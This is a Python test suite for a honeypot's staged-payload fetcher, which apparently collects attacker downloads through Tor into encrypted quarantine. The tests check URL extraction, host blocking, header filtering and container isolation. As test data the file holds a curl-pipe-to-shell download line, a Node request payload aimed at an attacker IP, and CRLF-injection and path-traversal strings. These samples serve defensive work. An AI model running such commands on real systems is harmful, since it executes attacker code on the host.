"""The staged-payload fetcher: URL extraction, job isolation, fetch bounds, and its quadlets.

The fetcher is the only part of the fleet that reaches attacker infrastructure, so the tests
pin the properties that make that safe: decoys only queue, the fetcher refuses our own address
space and redirects, it bounds the read, it never writes the body back, and its containers have
no host port and the fetcher no direct route out.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from honeylens.honeypots import stage_fetch, stage_fetcher, stage_units

# --------------------------------------------------------------- URL extraction


def test_literal_urls_are_extracted_and_trimmed():
    body = b"curl -fsSL http://oracle.example.top/b2f628/b.sh | sh; echo done"
    assert stage_fetch.candidate_urls(body) == ["http://oracle.example.top/b2f628/b.sh"]


def test_node_fetch_and_pipe_form_becomes_a_url():
    body = (
        b"{\"_prefix\":\"process.mainModule.require('http').request({host:'94.249.230.216', "
        b"port:80, path:'/rondo.aqu', headers:{'User-Agent':'node'}},r=>r.pipe(...))"
    )
    assert stage_fetch.candidate_urls(body) == ["http://94.249.230.216/rondo.aqu"]


def test_node_form_with_tls_port_is_https():
    body = b"host:'stage.example.net', port:443, path:'/x'"
    assert stage_fetch.candidate_urls(body) == ["https://stage.example.net/x"]


def test_a_body_with_no_url_yields_nothing():
    assert stage_fetch.candidate_urls(b'{"accepted":true}') == []
    assert stage_fetch.candidate_urls(b"") == []


def test_url_count_is_bounded(monkeypatch):
    monkeypatch.setattr(stage_fetch, "MAX_URLS_PER_BODY", 2)
    body = b"http://a.test/1 http://b.test/2 http://c.test/3 http://d.test/4"
    assert len(stage_fetch.candidate_urls(body)) == 2


# ------------------------------------------------------------------- submitting


def test_submit_writes_one_job_file_and_only_allowed_headers(tmp_path, monkeypatch):
    monkeypatch.setattr(stage_fetch, "JOB_DIR", tmp_path)
    stage_fetch.reset_for_tests()
    job_id = stage_fetch.submit(
        "http://x.test/p",
        source="honeypot-express",
        headers={"user-agent": "node", "cookie": "secret=1", "x-evil": "nope"},
        reason="t",
    )
    assert job_id
    files = list(tmp_path.glob("*.json"))
    assert len(files) == 1
    job = json.loads(files[0].read_text())
    assert job["url"] == "http://x.test/p"
    assert job["headers"] == {"user-agent": "node"}  # cookie and x-evil dropped
    assert job["source"] == "honeypot-express"


def test_submit_rejects_non_http_and_respects_the_cap(tmp_path, monkeypatch):
    monkeypatch.setattr(stage_fetch, "JOB_DIR", tmp_path)
    monkeypatch.setattr(stage_fetch, "MAX_JOBS_PER_WINDOW", 1)
    stage_fetch.reset_for_tests()
    assert stage_fetch.submit("ftp://x.test/p", source="s") is None
    assert stage_fetch.submit("file:///etc/passwd", source="s") is None
    assert stage_fetch.submit("http://x.test/a", source="s")
    assert stage_fetch.submit("http://x.test/b", source="s") is None  # cap reached
    assert len(list(tmp_path.glob("*.json"))) == 1


def test_submit_does_not_raise_on_a_malformed_url(tmp_path, monkeypatch):
    # A greedy literal-URL match can be malformed (urlsplit raises ValueError on it). submit must
    # swallow that and return None, never let it reach the decoy's connection handler.
    monkeypatch.setattr(stage_fetch, "JOB_DIR", tmp_path)
    stage_fetch.reset_for_tests()
    assert stage_fetch.submit("http://[bad/a", source="s") is None
    assert stage_fetch.submit("http://h:99999/a", source="s") is None
    assert list(tmp_path.glob("*.json")) == []


def test_boilerplate_hosts_are_not_candidates():
    body = b'<x xmlns="http://www.w3.org/2001/XMLSchema" href="http://real.example.net/p"/>'
    assert stage_fetch.candidate_urls(body) == ["http://real.example.net/p"]


def test_a_malformed_url_is_not_a_candidate():
    assert stage_fetch.candidate_urls(b"grab http://[bad/a now") == []


def test_loader_user_agent_matches_the_tool_in_the_body():
    assert stage_fetch.loader_user_agent(b"curl -fsSL http://x/y | sh") == "curl/7.88.1"
    assert stage_fetch.loader_user_agent(b"wget http://x/y") == "Wget/1.21.3"
    assert "python-requests" in stage_fetch.loader_user_agent(b"requests.get('http://x/y')")
    assert stage_fetch.loader_user_agent(b"http.request({host:'x'})") == "node"
    assert stage_fetch.loader_user_agent(b"{}") == "node"  # the React2Shell default


# ------------------------------------------------------------ fetcher guardrails


@pytest.mark.parametrize(
    "host",
    [
        "127.0.0.1",
        "10.0.0.5",
        "192.168.1.1",
        "169.254.1.1",
        "::1",
        "fe80::1",
        "0.0.0.0",
        "100.64.0.1",  # CGNAT
        "2130706433",  # 127.0.0.1 as a 32-bit integer
        "0x7f000001",  # 127.0.0.1 as hex
        "127.1",  # a short IPv4 form
        "127.0.0.0x1",  # mixed dotted-hex inet_aton resolves to 127.0.0.1
        "localhost",
        "abcdefabcdefabcd.onion",  # a hidden service
    ],
)
def test_forbidden_hosts_are_refused(host):
    assert stage_fetcher._host_is_forbidden(host) is True


@pytest.mark.parametrize("host", ["94.249.230.216", "example.com", "8.8.8.8", "a.co"])
def test_public_hosts_are_allowed(host):
    assert stage_fetcher._host_is_forbidden(host) is False


def test_a_crafted_path_is_refused_before_any_connection(monkeypatch):
    monkeypatch.setattr(
        stage_fetcher,
        "_socks5_connect",
        lambda *a, **k: pytest.fail("connected despite a control character in the path"),
    )
    for url in ["http://x.test/a b", "http://x.test/a\r\nHost: evil", "http://x.test/a\x00"]:
        with pytest.raises(OSError):
            stage_fetcher._fetch(url, {}, 5)


def test_only_allowlisted_clean_headers_are_sent(monkeypatch):
    sent = {}

    class _Sock:
        def sendall(self, data):
            sent["req"] = data

        def recv(self, n):
            return b""

        def settimeout(self, t):
            pass

        def close(self):
            pass

    monkeypatch.setattr(stage_fetcher, "_socks5_connect", lambda *a, **k: _Sock())
    stage_fetcher._fetch(
        "http://x.test/p",
        {"user-agent": "node", "x-evil": "1", "accept": "a\r\nInjected: y", "cookie": "s=1"},
        5,
    )
    req = sent["req"].decode("latin-1")
    assert "User-Agent: node\r\n" in req
    assert "X-Evil" not in req and "Cookie" not in req  # not allowlisted
    assert "Injected" not in req  # CRLF value dropped


def test_samples_are_stored_by_content_hash_and_deduplicated(tmp_path, monkeypatch):
    monkeypatch.setattr(stage_fetcher, "QUARANTINE_DIR", tmp_path / "q")
    from cryptography.fernet import Fernet

    fernet = Fernet(Fernet.generate_key())
    sha = __import__("hashlib").sha256(b"data").hexdigest()
    path = stage_fetcher._store_sample(fernet, sha, b"data")
    assert Path(path).name == f"{sha}.bin.enc"
    assert (tmp_path / "q").resolve() in Path(path).resolve().parents
    # The same payload a second time keeps the first file (named by content, so one copy).
    assert stage_fetcher._store_sample(fernet, sha, b"data") == path
    assert len(list((tmp_path / "q").glob("*.bin.enc"))) == 1
    # A name that is not a sha256 is refused rather than trusted into a path.
    with pytest.raises(OSError):
        stage_fetcher._store_sample(fernet, "../../etc/evil", b"data")


def test_quarantine_cap_drops_new_samples_without_losing_the_record(tmp_path, monkeypatch):
    monkeypatch.setattr(stage_fetcher, "QUARANTINE_DIR", tmp_path / "q")
    monkeypatch.setattr(stage_fetcher, "QUARANTINE_MAX_BYTES", 1)  # already over on any write
    from cryptography.fernet import Fernet

    fernet = Fernet(Fernet.generate_key())
    (tmp_path / "q").mkdir()
    (tmp_path / "q" / "seed.bin.enc").write_bytes(b"xx")  # pushes dir over the 1-byte cap
    sha = __import__("hashlib").sha256(b"new").hexdigest()
    assert stage_fetcher._store_sample(fernet, sha, b"new") is None  # dropped, not stored
    assert not (tmp_path / "q" / f"{sha}.bin.enc").exists()


def test_the_read_stops_at_the_total_deadline(monkeypatch):
    # A socket that always returns one byte, never EOF, must not loop past the deadline.
    class _Drip:
        def sendall(self, data):
            pass

        def settimeout(self, t):
            pass

        def recv(self, n):
            return b"x"

        def close(self):
            pass

    monkeypatch.setattr(stage_fetcher, "_socks5_connect", lambda *a, **k: _Drip())
    monkeypatch.setattr(stage_fetcher, "MAX_BYTES", 10**9)
    import time as _t

    start = _t.monotonic()
    stage_fetcher._fetch("http://x.test/p", {}, 0.3)
    assert _t.monotonic() - start < 5  # bounded by the 0.3s deadline, not MAX_BYTES


def test_the_request_is_http_1_0_with_host_and_port(monkeypatch):
    # HTTP/1.0 so the server cannot answer with chunked framing (which would corrupt the saved
    # bytes and their hash). The Host header carries the non-default port.
    sent = {}

    class _Sock:
        def sendall(self, data):
            sent["req"] = data.decode("latin-1")

        def recv(self, n):
            return b""

        def settimeout(self, t):
            pass

        def close(self):
            pass

    monkeypatch.setattr(stage_fetcher, "_socks5_connect", lambda *a, **k: _Sock())
    stage_fetcher._fetch("http://stage.example.net:8080/x", {}, 5)
    assert sent["req"].startswith("GET /x HTTP/1.0\r\n")
    assert "Host: stage.example.net:8080\r\n" in sent["req"]


def test_a_headerless_payload_is_stored_whole_not_swallowed():
    # A dropper on a raw TCP listener can return bytes with no HTTP preamble; the whole response
    # must be the body (status None), never split into an empty body.
    res = stage_fetcher._split_response(b"\x7fELF....rest-of-binary", tls_fp=None, truncated=False)
    assert res.status is None
    assert res.body == b"\x7fELF....rest-of-binary"
    # And a normal HTTP response still splits head from body.
    res2 = stage_fetcher._split_response(b"HTTP/1.0 200 OK\r\nServer: x\r\n\r\nBODY", None, False)
    assert res2.status == 200 and res2.body == b"BODY"


def test_a_failed_fetch_does_not_dedup_away_later_retries(monkeypatch):
    limiter = stage_fetcher._RateLimiter()
    monkeypatch.setattr(stage_fetcher, "_emit", lambda ev: ev)

    def _boom(*a, **k):
        raise OSError("circuit not built yet")

    monkeypatch.setattr(stage_fetcher, "_fetch", _boom)
    job = {"job_id": "j", "url": "http://x.test/p", "source": "s"}
    assert stage_fetcher.process_job(job, fernet=None, limiter=limiter)["outcome"] == "fetch_failed"
    # The URL was not remembered as done, so a retry is attempted (fails again), not deduplicated.
    assert stage_fetcher.process_job(job, fernet=None, limiter=limiter)["outcome"] == "fetch_failed"


def test_the_result_event_is_our_own_loopback_traffic_with_a_job_id(monkeypatch, tmp_path):
    monkeypatch.setattr(stage_fetcher, "QUARANTINE_DIR", tmp_path / "q")
    from cryptography.fernet import Fernet

    result = stage_fetcher.FetchResult(200, {"content-type": "x"}, b"B", False, None)
    monkeypatch.setattr(stage_fetcher, "_fetch", lambda *a, **k: result)
    monkeypatch.setattr(stage_fetcher, "write_record", lambda rec: None)
    rec = stage_fetcher.process_job(
        {"job_id": "job123", "url": "http://x.test/p", "source": "honeypot-express"},
        fernet=Fernet(Fernet.generate_key()),
        limiter=stage_fetcher._RateLimiter(),
    )
    # src_ip is loopback (our own fetch), never 0.0.0.0 or the target, so it is excluded from
    # actor profiling everywhere; the job id correlates the record to the decoy's queued row.
    assert rec["peer_ip"] == "127.0.0.1"
    assert rec["event"]["job_id"] == "job123"
    assert rec["event"]["target_host"] == "x.test"


def test_run_once_removes_the_claimed_job_after_processing(monkeypatch, tmp_path):
    monkeypatch.setattr(stage_fetch, "JOB_DIR", tmp_path)
    monkeypatch.setattr(stage_fetcher, "JOB_DIR", tmp_path)
    stage_fetch.reset_for_tests()
    stage_fetch.submit("http://x.test/p", source="s")
    monkeypatch.setattr(stage_fetcher, "process_job", lambda *a, **k: None)
    stage_fetcher.run_once(fernet=None, limiter=None)
    # Nothing is left on the shared volume: not in the drop dir, not in claimed/.
    assert list(tmp_path.glob("*.json")) == []
    assert list((tmp_path / "claimed").glob("*.json")) == []


def test_stage_fetcher_rows_are_not_run_through_the_attack_classifier():
    # Our own fetch record names the attacker URL but is not attacker traffic: ingest must store
    # it with no attack_types and never raise a SIEM alert on a request we made.
    from honeylens.ingest import honeypot as ing

    called = []
    rec = {
        "verdict": None,
        "honeypot": "stage-fetcher",
        "source": "honeypot-stage-fetcher",
        "proto": "HTTP",
        "metadata": {"url": "http://host/rondo.aqu", "outcome": "fetched"},
    }
    orig = ing.classify_event_row
    try:
        ing.classify_event_row = lambda *a, **k: called.append(1) or []
        atype, rows = ing._attack_hits(rec, payload="stage-fetch fetched http://host/rondo.aqu")
    finally:
        ing.classify_event_row = orig
    assert atype is None and rows == []
    assert called == []  # the classifier was not run at all


def test_fetch_refuses_a_private_target_without_touching_the_network(monkeypatch):
    # _socks5_connect must never be called for a forbidden host.
    monkeypatch.setattr(
        stage_fetcher,
        "_socks5_connect",
        lambda *a, **k: pytest.fail("connected to a forbidden host"),
    )
    with pytest.raises(OSError, match="forbidden"):
        stage_fetcher._fetch("http://10.1.2.3/x", {}, 5)


def test_process_job_rate_limits_a_host_without_fetching(monkeypatch):
    limiter = stage_fetcher._RateLimiter()
    monkeypatch.setattr(stage_fetcher, "PER_HOST_PER_MIN", 0)
    emitted = {}
    monkeypatch.setattr(stage_fetcher, "_emit", lambda ev: emitted.update(ev) or ev)
    monkeypatch.setattr(
        stage_fetcher, "_fetch", lambda *a, **k: pytest.fail("fetched despite the rate limit")
    )
    stage_fetcher.process_job(
        {"job_id": "j", "url": "http://x.test/p", "source": "s"}, fernet=None, limiter=limiter
    )
    assert emitted["outcome"] == "rate_limited"


def test_a_result_event_never_carries_the_body(monkeypatch, tmp_path):
    monkeypatch.setattr(stage_fetcher, "QUARANTINE_DIR", tmp_path / "q")
    from cryptography.fernet import Fernet

    fernet = Fernet(Fernet.generate_key())
    result = stage_fetcher.FetchResult(
        status=200,
        headers={"content-type": "text/html"},
        body=b"MALICIOUS-BYTES",
        truncated=False,
        tls_fingerprint=None,
    )
    monkeypatch.setattr(stage_fetcher, "_fetch", lambda *a, **k: result)
    written = {}
    monkeypatch.setattr(stage_fetcher, "write_record", lambda rec: written.update(rec))
    rec = stage_fetcher.process_job(
        {"job_id": "abc", "url": "http://x.test/p", "source": "honeypot-express"},
        fernet=fernet,
        limiter=stage_fetcher._RateLimiter(),
    )
    blob = json.dumps(rec)
    assert "MALICIOUS-BYTES" not in blob
    assert "MALICIOUS" not in json.dumps(written)
    assert rec["event"]["sha256"] == __import__("hashlib").sha256(b"MALICIOUS-BYTES").hexdigest()
    assert rec["event"]["bytes"] == len(b"MALICIOUS-BYTES")
    # The sample is on disk, encrypted — not the plaintext.
    stored = Path(rec["event"]["stored_encrypted"]).read_bytes()
    assert b"MALICIOUS" not in stored
    assert fernet.decrypt(stored) == b"MALICIOUS-BYTES"


def test_run_once_claims_each_job_exactly_once(monkeypatch, tmp_path):
    monkeypatch.setattr(stage_fetch, "JOB_DIR", tmp_path)
    monkeypatch.setattr(stage_fetcher, "JOB_DIR", tmp_path)
    stage_fetch.reset_for_tests()
    stage_fetch.submit("http://x.test/p", source="s")
    calls = []
    monkeypatch.setattr(
        stage_fetcher, "process_job", lambda job, fernet, limiter: calls.append(job["url"])
    )
    assert stage_fetcher.run_once(fernet=None, limiter=None) == 1
    assert stage_fetcher.run_once(fernet=None, limiter=None) == 0  # already claimed
    assert calls == ["http://x.test/p"]
    assert (tmp_path / "claimed").is_dir()
    assert not list(tmp_path.glob("*.json"))


# ------------------------------------------------------------------- the units


def test_the_fetcher_has_no_direct_route_out_and_no_host_port():
    unit = stage_units.fetcher_unit(
        state_dir="/var/lib/honeylens", registry="localhost", image_tag="1.0.0"
    )
    assert "Network=honeylens-tor.network" in unit
    assert "Network=pasta" not in unit  # no host-local egress
    assert "Network=honeylens-torout.network" not in unit  # not on the egress network either
    assert "PublishPort" not in unit  # nothing published
    assert "Environment=HONEYLENS_STAGE_SOCKS_HOST=hp-tor" in unit
    assert "Volume=/var/lib/honeylens/quarantine:/var/lib/honeylens/quarantine:Z" in unit
    assert "DropCapability=ALL" in unit and "ReadOnly=true" in unit


def test_tor_serves_the_internal_net_and_reaches_out_but_publishes_nothing():
    unit = stage_units.tor_unit(registry="localhost", image_tag="1.0.0")
    assert "Network=honeylens-tor.network" in unit  # serves the fetcher
    assert "Network=honeylens-torout.network" in unit  # Tor's egress, a second bridge
    assert "Network=pasta" not in unit  # bridge+pasta is rejected by podman
    assert "PublishPort" not in unit  # but nothing is exposed to the host
    assert "Image=localhost/honeylens/tor:1.0.0" in unit


def test_the_internal_network_has_no_outbound_but_the_egress_one_does():
    assert "Internal=true" in stage_units.network_unit()
    assert "Internal=true" not in stage_units.egress_network_unit()


def test_write_units_emits_both_networks_the_proxy_and_the_fetcher(tmp_path):
    written = stage_units.write_units(
        tmp_path, state_dir="/s", registry="localhost", image_tag="1.0.0"
    )
    names = {p.name for p in written}
    assert names == {
        "honeylens-tor.network",
        "honeylens-torout.network",
        "hp-tor.container",
        "stage-fetcher.container",
    }


def test_the_service_is_runnable_and_listed_but_not_a_bait():
    """The runner and the image build resolve it (it is in the --list table and BY_NAME), but it
    is NOT in HONEYPOTS, so the decoy-facing artifacts never treat it as a bait."""
    from honeylens.honeypots import cli, manifest

    assert "stage-fetcher" in manifest.BY_NAME
    assert manifest.get("stage-fetcher").service is True
    assert all(hp.name != "stage-fetcher" for hp in manifest.HONEYPOTS)
    assert "stage-fetcher" in cli._table()
